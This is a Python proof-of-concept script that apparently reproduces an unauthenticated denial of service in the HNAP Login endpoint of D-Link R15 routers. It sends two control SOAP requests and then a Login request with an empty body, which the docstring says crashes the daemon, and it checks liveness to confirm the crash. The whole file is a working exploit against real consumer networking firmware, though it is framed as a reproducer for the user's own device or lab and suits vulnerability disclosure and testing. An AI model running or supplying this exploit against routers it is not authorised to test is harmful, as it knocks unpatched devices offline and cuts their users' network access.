#!/usr/bin/env python3
"""Unauthenticated DoS in D-Link R15 HNAP `Login` — minimal reproducer.

Sends three requests over TLS to POST /DHMAPI/ and reports the daemon's liveness
after each one:

    control   GetDeviceSettings                     expect 200, daemon alive
    control   Login with Action+Username+Password   expect 200, daemon alive
    exploit   Login with an empty body              expect no response, daemon gone

The two controls are not decoration. Without them a "no response" from the third
request could equally mean a bad request format, an unreachable port, or a slow
server. With them, the only variable left is the body shape.

Why liveness and not a status code
----------------------------------
The guest faults inside the daemon process, so there is no HTTP error to read:
the connection is closed and the process is gone. A status-code oracle would
report "no response" for a merely slow server too. Set --liveness to a shell
command that exits 0 while the daemon is up, and this script will use it. If it
is omitted, the script reports status codes only and cannot tell a crash from a
timeout -- which is stated in the output rather than papered over.

Usage
-----
    ./poc_login_dos.py --port 443 --liveness 'true'
    ./poc_login_dos.py --port 443 \\
        --liveness 'curl -sk -o /dev/null -m 3 https://127.0.0.1/'

Nothing here is a scanner. Point it at your own device or your own lab copy.
"""
import argparse
import socket
import ssl
import subprocess
import sys
import time

SOAP_NS = "http://schemas.xmlsoap.org/soap/envelope/"
HNAP_NS = "http://purenetworks.com/HNAP1/"


def envelope(action, inner=""):
    return ('<?xml version="1.0" encoding="utf-8"?>'
            '<soap:Envelope xmlns:soap="%s">'
            '<soap:Body><%s xmlns="%s">%s</%s></soap:Body></soap:Envelope>'
            % (SOAP_NS, action, HNAP_NS, inner, action)).encode()


def send(host, port, action, inner="", timeout=8.0):
    """One request over one fresh TLS connection. Returns the status line."""
    body = envelope(action, inner)
    req = ("POST /DHMAPI/ HTTP/1.0\r\n"
           "Host: %s\r\n"
           "Content-Type: text/xml; charset=utf-8\r\n"
           "SOAPAction: \"%s%s\"\r\n"
           "API-Action: %s\r\n"
           "Content-Length: %d\r\n\r\n" % (host, HNAP_NS, action, action, len(body))
           ).encode() + body
    try:
        ctx = ssl._create_unverified_context()
        sock = ctx.wrap_socket(socket.create_connection((host, port), timeout))
        sock.settimeout(timeout)
        sock.sendall(req)
        try:
            first = sock.recv(256)
        except OSError as exc:
            return "OSERR:" + type(exc).__name__
        finally:
            sock.close()
        if not first:
            return "<empty>"
        return first.split(b"\r\n")[0].decode(errors="replace")
    except OSError as exc:
        return "OSERR:" + type(exc).__name__


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, required=True,
                    help="the port serving HTTPS (the device's 443, or the "
                         "published port of a lab container)")
    ap.add_argument("--liveness", default=None,
                    help="shell command that exits 0 while the daemon is up; "
                         "required to distinguish a crash from a timeout")
    ap.add_argument("--settle", type=float, default=1.0,
                    help="seconds to wait before the liveness check (default 1.0)")
    args = ap.parse_args()

    def alive():
        if not args.liveness:
            return None
        return subprocess.run(args.liveness, shell=True,
                              capture_output=True).returncode == 0

    if alive() is False:
        print("daemon is not answering before the test; aborting")
        return 2

    steps = [
        ("control  GetDeviceSettings", "GetDeviceSettings", ""),
        ("control  Login (full fields)", "Login",
         "<Action>request</Action><Username>Admin</Username>"
         "<LoginPassword></LoginPassword>"),
        ("exploit  Login (empty body)", "Login", ""),
    ]

    results = []
    for label, action, inner in steps:
        if alive() is False:
            results.append((label, "SKIPPED-daemon-already-down", False))
            break
        status = send(args.host, args.port, action, inner)
        time.sleep(args.settle)  # intentional-sleep: let the guest fault before the liveness check
        now_alive = alive()
        results.append((label, status, now_alive))
        shown = "unknown (no --liveness)" if now_alive is None else now_alive
        print("%-30s %-24s daemon_alive=%s" % (label, status, shown))

    if args.liveness is None:
        print("\nNo --liveness command was given, so 'no response' on the exploit "
              "step cannot be attributed to a crash. Re-run with a liveness check.")
        return 3

    crashed = results and results[-1][2] is False
    controls_ok = all(r[2] is True for r in results[:-1])
    print("\ncontrols survived: %s" % controls_ok)
    print("exploit terminated the daemon: %s" % crashed)
    if crashed and controls_ok:
        print("REPRODUCED")
        return 0
    print("NOT REPRODUCED")
    return 1


if __name__ == "__main__":
    sys.exit(main())
